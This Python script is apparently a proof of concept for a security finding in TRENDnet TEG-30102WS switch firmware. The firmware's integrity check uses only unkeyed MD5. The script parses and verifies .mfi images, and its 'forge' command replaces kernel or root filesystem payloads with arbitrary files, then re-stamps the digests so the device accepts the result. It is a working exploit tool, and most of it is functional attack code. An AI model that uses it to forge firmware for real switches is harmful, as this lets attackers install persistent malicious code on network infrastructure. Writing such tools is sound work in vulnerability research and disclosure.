#!/usr/bin/env python3
"""TRENDnet / Microchip `.mfi` ("vimage") firmware image tool - PoC for B16-23.

Implements the *effective* integrity check of TRENDnet TEG-30102WS v1.00.21 as
reversed from /usr/bin/switch_app (firmware_check @0x62d720,
mscc_vimage_validate @0x631284, mscc_vimage_stage2_check_tlv @0x632860):

  header (0x5c bytes): u32 magic1, magic2, version, hdr_size, signed_end@0x10,
                       platform[32]@0x14, soc[32]@0x34, family@0x54, sig_type@0x58
  TLV chain from hdr_size to signed_end: u32 type, len (header incl.), size (payload)
      type 1 = "signature" (first TLV, payload = 16-byte MD5 for sig_type 1)
      type 0 = kernel (xz), type 2 = stage-1 rootfs (squashfs), 3/4 = kernel cmdline, 5 = stage-1 kernel (xz)
  stage-2 TLV chain from signed_end to EOF:
      u32 magic 0xA7B263FE, version, total_len@8, payload_len@0xC, sig_type@0x10, image_type@0x14, name_len@0x18 ...
      last 16 bytes of each TLV = MD5 (for sig_type 1)

  kernel region "signature" = MD5(img[0:sig_off] || 16 zero bytes || img[sig_off+16:signed_end])
  stage-2 TLV "signature"  = MD5(tlv[0:total_len-16])
No key material is involved anywhere for sig_type == 1, which is what the
official image uses, so anyone can (re)sign any content.

usage:
  mfi_tool.py info   <image.mfi>
  mfi_tool.py verify <image.mfi>
  mfi_tool.py forge  <orig.mfi> <out.mfi> --replace-tlv TYPE:FILE [--no-restamp]
        replace the payload of the kernel-region TLV with the given TYPE by the
        contents of FILE (TLV lengths and header signed_end are fixed up);
        re-compute and store the MD5 unless --no-restamp is given (control).
"""
import hashlib
import struct
import sys

MAGIC1, MAGIC2 = 0xEDD4D5DE, 0x987B4C4D
S2_MAGIC = 0xA7B263FE
HDR = 0x5C


def u32(b, o):
    return struct.unpack_from('<I', b, o)[0]


def md5(b):
    return hashlib.md5(b).digest()


def parse(b):
    h = dict(magic1=u32(b, 0), magic2=u32(b, 4), version=u32(b, 8), hdr_size=u32(b, 0xC),
             signed_end=u32(b, 0x10), platform=b[0x14:0x34].split(b'\0')[0],
             soc=b[0x34:0x54].split(b'\0')[0], family=u32(b, 0x54), sig_type=u32(b, 0x58))
    tlvs, off = [], h['hdr_size']
    while off + 12 <= h['signed_end']:
        t, ln, sz = struct.unpack_from('<III', b, off)
        if ln < 12 or off + ln > h['signed_end']:
            raise SystemExit('bad TLV at 0x%x' % off)
        tlvs.append(dict(off=off, type=t, len=ln, size=sz))
        off += ln
    s2 = []
    while off + 20 <= len(b):
        magic, ver, total, payload, sig_type, itype, nlen = struct.unpack_from('<7I', b, off)
        if magic != S2_MAGIC or total < 36 or off + total > len(b):
            raise SystemExit('bad stage-2 TLV at 0x%x' % off)
        s2.append(dict(off=off, ver=ver, total=total, payload=payload, sig_type=sig_type,
                       itype=itype, nlen=nlen))
        off += total
    return h, tlvs, s2


def info(path):
    b = open(path, 'rb').read()
    h, tlvs, s2 = parse(b)
    print('file            %s (%d bytes) sha256=%s' % (path, len(b), hashlib.sha256(b).hexdigest()))
    print('header          magic1=0x%08x magic2=0x%08x version=%d hdr_size=0x%x signed_end=0x%08x' % (
        h['magic1'], h['magic2'], h['version'], h['hdr_size'], h['signed_end']))
    print('                platform=%r soc=%r family=%d sig_type@0x58=%d (%s)' % (
        h['platform'], h['soc'], h['family'], h['sig_type'], {1: 'plain MD5', 2: 'RSA-SHA256', 3: 'RSA-SHA512'}.get(h['sig_type'], '?')))
    for t in tlvs:
        print('TLV  @0x%08x   type=%-2d len=0x%-8x size=0x%-8x payload@0x%08x' % (t['off'], t['type'], t['len'], t['size'], t['off'] + 12))
    for t in s2:
        print('S2   @0x%08x   ver=%d total=0x%-8x payload=0x%-8x sig_type@+0x10=%d image_type=%d name_len=%d' % (
            t['off'], t['ver'], t['total'], t['payload'], t['sig_type'], t['itype'], t['nlen']))


def verify(path):
    b = open(path, 'rb').read()
    h, tlvs, s2 = parse(b)
    ok_all = True
    sig = tlvs[0]
    sig_off = sig['off'] + 12
    stored = b[sig_off:sig_off + 16]
    calc = md5(b[0:sig_off] + b'\0' * 16 + b[sig_off + 16:h['signed_end']])
    ok = h['sig_type'] == 1 and sig['type'] == 1 and sig['size'] == 16 and stored == calc
    ok_all &= ok
    print('kernel region [0x0,0x%08x) sig_type=%d  stored=%s  md5=%s  %s' % (
        h['signed_end'], h['sig_type'], stored.hex(), calc.hex(), 'MATCH' if ok else 'MISMATCH'))
    for t in s2:
        o, n = t['off'], t['total']
        stored = b[o + n - 16:o + n]
        calc = md5(b[o:o + n - 16])
        ok = t['sig_type'] == 1 and stored == calc
        ok_all &= ok
        print('stage2 TLV   [0x%08x,0x%08x) sig_type=%d  stored=%s  md5=%s  %s' % (
            o, o + n, t['sig_type'], stored.hex(), calc.hex(), 'MATCH' if ok else 'MISMATCH'))
    print('RESULT: %s (all digests are unkeyed MD5)' % ('all checks pass' if ok_all else 'check fails'))
    return 0 if ok_all else 1


def forge(src, dst, replace, restamp):
    b = bytearray(open(src, 'rb').read())
    h, tlvs, s2 = parse(bytes(b))
    rep_type, rep_file = replace.split(':', 1)
    rep_type = int(rep_type)
    new_payload = open(rep_file, 'rb').read()
    out = bytearray(b[:HDR])
    sig_off = None
    for t in tlvs:
        if t['type'] == rep_type:
            payload = new_payload
        else:
            payload = bytes(b[t['off'] + 12:t['off'] + t['len']])
        if t['type'] == 1:
            sig_off = len(out) + 12
        out += struct.pack('<III', t['type'], 12 + len(payload), len(payload)) + payload
    signed_end = len(out)
    struct.pack_into('<I', out, 0x10, signed_end)           # header.signed_end
    out += b[h['signed_end']:]                              # stage-2 chain verbatim
    if restamp:
        out[sig_off:sig_off + 16] = md5(bytes(out[0:sig_off]) + b'\0' * 16 + bytes(out[sig_off + 16:signed_end]))
    open(dst, 'wb').write(out)
    print('wrote %s (%d bytes, signed_end 0x%x -> 0x%x, %s)' % (
        dst, len(out), h['signed_end'], signed_end, 'MD5 re-stamped' if restamp else 'original MD5 kept (control)'))


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 2
    cmd, path = sys.argv[1], sys.argv[2]
    if cmd == 'info':
        info(path)
        return 0
    if cmd == 'verify':
        return verify(path)
    if cmd == 'forge' and len(sys.argv) >= 5:
        opts = sys.argv[4:]
        replace = next((a.split('=', 1)[1] for a in opts if a.startswith('--replace-tlv=')), None)
        if replace is None and '--replace-tlv' in opts:
            replace = opts[opts.index('--replace-tlv') + 1]
        if replace is None:
            raise SystemExit('forge needs --replace-tlv=TYPE:FILE')
        return forge(path, sys.argv[3], replace, '--no-restamp' not in sys.argv[4:])
    print(__doc__)
    return 2


if __name__ == '__main__':
    sys.exit(main())
